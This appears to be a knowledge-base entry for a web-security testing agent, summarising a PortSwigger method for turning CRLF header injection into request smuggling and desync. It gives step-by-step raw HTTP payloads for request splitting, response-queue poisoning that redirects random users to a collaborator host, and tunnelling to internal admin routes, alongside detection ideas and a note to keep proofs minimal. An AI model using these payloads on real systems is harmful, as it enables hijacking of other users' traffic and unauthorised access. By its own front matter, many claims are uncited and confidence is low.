---
agent: webapp
version: 1
updated: '2026-11-05'
last_confirmed: '2026-11-05'
sources: 1
claims: 75
single_source_claims: 39
uncited_claims: 36
confidence: low
from_proposal: 20261105-112626.json
---

# HTTP Header Injection to CRLF-Powered Desync

HTTP header injection vulnerabilities can be escalated from simple header manipulation to full request smuggling and desync attacks by exploiting CRLF sequences to split requests. When injection occurs in headers processed upstream of the main application server, attackers can desync front-end and back-end, poisoning response queues to affect random users. The exploitation follows a systematic methodology: detecting injection position, validating desync capability, discovering redirect gadgets, and combining primitives for exploitation.

## When this applies

- Applications with header injection vulnerabilities (URL path, custom headers, Host manipulation)
- Multi-tier architectures with front-end proxy/load balancer and back-end application servers
- Systems where custom headers are added upstream (X-Original-Path, X-Rewrite-URL, X-Forwarded-*)
- Endpoints with open redirects based on Host or X-Forwarded-Host headers
- Applications with static asset paths that perform redirects for path normalization

## Triage signals

- Header injection in path parameters (`/%0d%0a` sequences in URL)
- Custom headers appearing in responses that weren't explicitly set in request
- Different response status codes when injecting Host header via CRLF
- 400 Bad Request errors when testing CRLF + Host header combinations
- Redirect responses where Location header reflects Host or X-Forwarded-Host
- Static asset paths like /assets, /static, /resources that redirect to add trailing slash

## Investigation path

### Phase 1: Detect header injection position

1. Test basic CRLF injection in URL path [dea192c2a3b70885]:
   ```
   GET /%0d%0a%0d%0a HTTP/1.1
   Host: target.com
   ```
2. Record baseline status code (200, 404, etc.)
3. Test CRLF with Host header injection [dea192c2a3b70885]:
   ```
   GET /%0d%0aHost:%20x%0d%0a%0d%0a HTTP/1.1
   Host: target.com
   ```
4. If step 3 produces 400 error but step 2 does not, injection occurs in custom header after upstream Host header [dea192c2a3b70885]
5. This indicates the injected CRLF is processed upstream and attempts to override Host trigger validation errors

### Phase 2: Validate desync capability

1. Fuzz request-splitting payloads with different HTTP methods and versions [dea192c2a3b70885]:
   ```
   GET /%0d%0a%0d%0aGET%20/%20HTTP/13.37%0d%0aHost:%20example.com%0d%0aContent-Length:%20150%0d%0a%0d%0a HTTP/1.1
   ```
   ```
   GET /%0d%0a%0d%0aTRACE%20/%20HTTP/1.1%0d%0aHost:%20example.com%0d%0aContent-Length:%20150%0d%0a%0d%0a HTTP/1.1
   ```
2. Collect status codes from each fuzzing attempt [dea192c2a3b70885]
3. If 2-3 unique status codes are observed across different prefixes, desync is validated [dea192c2a3b70885]
4. Different status codes prove the upstream server is processing the smuggled request prefixes
5. Content-Length in smuggled request controls request boundaries for queue poisoning [dea192c2a3b70885]

### Phase 3: Discover redirect gadgets

1. Mini-crawl target domain for common static asset paths [dea192c2a3b70885]:
   ```
   /assets
   /static
   /resources
   /images
   /css
   /js
   ```
2. Test each path for redirect behavior when accessing without trailing slash
3. Check if redirects use Host or X-Forwarded-Host in Location header:
   ```
   GET /assets HTTP/1.1
   Host: attacker.com
   →
   HTTP/1.1 301 Moved Permanently
   Location: http://attacker.com/assets/
   ```
4. Paths that redirect with attacker-controlled host are usable gadgets [dea192c2a3b70885]
5. Alternative: test for any endpoint accepting X-Forwarded-Host header influence

### Phase 4: Combine desync primitive with redirect gadget

1. Construct exploit combining Phase 2 structure with Phase 3 gadget [dea192c2a3b70885]:
   ```
   GET /%0d%0a%0d%0aGET%20/assets%20HTTP/1.1%0d%0aHost:%20collaborator.net%0d%0aContent-Length:%20150%0d%0a%0d%0a HTTP/1.1
   Host: target.com
   ```
2. Send exploit request repeatedly over different connections (not connection reuse) [dea192c2a3b70885]
3. Monitor for redirects to collaborator domain in responses
4. If responses intended for other users contain redirect to attacker domain, queue poisoning succeeded [dea192c2a3b70885]
5. This proves arbitrary users can be redirected when desync affects response queue

### Test blind request tunnelling fallback

1. If full desync fails, test for access control bypass via request tunnelling [dea192c2a3b70885]
2. Inject internal-only paths in smuggled request:
   ```
   GET /%0d%0a%0d%0aGET%20/admin/internal%20HTTP/1.1%0d%0aHost:%20target.com%0d%0a%0d%0a HTTP/1.1
   ```
3. Check if response reveals content from internal routes not normally accessible
4. Request smuggling primitives can expose admin endpoints even without full queue poisoning

## Common vulnerable patterns

- **CRLF in custom upstream headers**: Injection point in X-Original-Path, X-Rewrite-URL not properly sanitized [dea192c2a3b70885]
- **Missing Host validation**: Allowing Host header override after initial processing
- **Redirect gadgets**: Static asset path normalization reflecting Host header [dea192c2a3b70885]
- **Response queue poisoning**: Desynced requests causing random users to receive attacker-controlled responses [dea192c2a3b70885]
- **Content-Length control**: Smuggled requests with attacker-controlled Content-Length to manipulate boundaries [dea192c2a3b70885]

## Proof of impact

- **Response queue poisoning**: Show multiple requests over different connections receive redirects to attacker domain [dea192c2a3b70885]
- **Random user impact**: Demonstrate exploit affects arbitrary users, not just attacker-initiated sessions
- **Cache poisoning potential**: Document that desync can be chained with cache poisoning for persistent impact
- **Internal route access**: Show access to admin or internal endpoints via request tunnelling [dea192c2a3b70885]
- **Minimal exploitation**: Provide clean proof without large-scale testing [dea192c2a3b70885]

## Detection ideas

- Alert on CRLF sequences (%0d%0a, \r\n) in URL paths or custom header values
- Monitor for malformed HTTP requests with unusual version strings (HTTP/13.37) [dea192c2a3b70885]
- Detect requests with Content-Length header in URL path injection attempts
- Flag sequential requests with varying HTTP methods (GET, TRACE, POST) to same path [dea192c2a3b70885]
- Monitor for 400 errors following pattern of CRLF + Host header injection attempts
- Alert on redirects where Location header points to external domains not in allowlist
- Detect response queue anomalies: responses with different target domains than request Host

## Pitfalls

- Testing over connection reuse may produce false positives—use fresh connections for each exploit attempt [dea192c2a3b70885]
- Some endpoints return 200 with limited data for low-privilege users—verify full desync vs. partial response
- Front-end validation may block CRLF in some contexts but miss others—test all injection points
- WAF or rate limiting may interfere with fuzzing—manual verification of key requests needed [dea192c2a3b70885]
- Full queue poisoning affects other users—keep exploitation minimal and coordinate with program [dea192c2a3b70885]
- 400 errors alone don't prove exploitability—must achieve distinct status codes in Phase 2 [dea192c2a3b70885]

## Related techniques

- Classic HTTP request smuggling (CL.TE, TE.CL)
- Cache poisoning via Host header manipulation
- Open redirect exploitation
- Session fixation via header injection

## Real-world cases

- PortSwigger automated CRLF desync: Four-phase methodology escalating header injection to exploitable desync—detect injection position via Host header 400 errors, validate desync with 2-3 distinct status codes from fuzzing, crawl for /assets redirect gadgets, combine for response queue poisoning affecting random users; automated in Burp Suite Attack Technology; research paper previously published, post describes automation [dea192c2a3b70885]

## Open questions

- What specific crawling patterns identify redirect gadgets beyond static asset paths? [dea192c2a3b70885]
- How does blind request tunnelling fallback differ in exploitation from full desync? [dea192c2a3b70885]
- What are bail points and thresholds for tentative vs validated findings in automation? [dea192c2a3b70885]
- How does methodology adapt for HTTP/2 or HTTP/3 where CRLF behavior differs? [dea192c2a3b70885]
- Why is Content-Length value set to 150 specifically in smuggled requests? [dea192c2a3b70885]

## Takeaways

- When testing header injection, first determine injection position: send GET /%0d%0a%0d%0a as baseline, then GET /%0d%0aHost:%20x%0d%0a%0d%0a—if the second triggers 400, your injection lands in a custom header after the upstream Host header [dea192c2a3b70885]
- Validate desync capability by fuzzing request-splitting payloads with different HTTP methods (GET, TRACE) and unusual version strings (HTTP/13.37)—collect 2-3 distinct status codes as proof the upstream is processing your split requests [dea192c2a3b70885]
- Before attempting exploitation, crawl for redirect gadgets that respond to Host or X-Forwarded-Host headers—look for path normalization redirects like /assets to /assets/ that reflect the host in Location header [dea192c2a3b70885]
- Structure desync exploits with Content-Length in the smuggled request to control request boundaries and poison the response queue—test over multiple fresh connections to avoid false positives [dea192c2a3b70885]
- If full desync fails but header injection is validated, fall back to blind request tunnelling checks for access control bypasses—the same primitive may still expose internal routes [dea192c2a3b70885]
- Header injection in path parameters can propagate to custom upstream headers (X-Original-Path, X-Rewrite-URL) not just the path itself—test the actual upstream behavior, not just the front-end [dea192c2a3b70885]
- When reporting desync, show minimal exploit that redirects random users rather than attempting response queue poisoning at scale—programs accept the safer proof and it chains with cache poisoning for full impact [dea192c2a3b70885]

## Sources

- [dea192c2a3b70885](https://portswigger.net/research/making-http-header-injection-critical-with-one-prompt)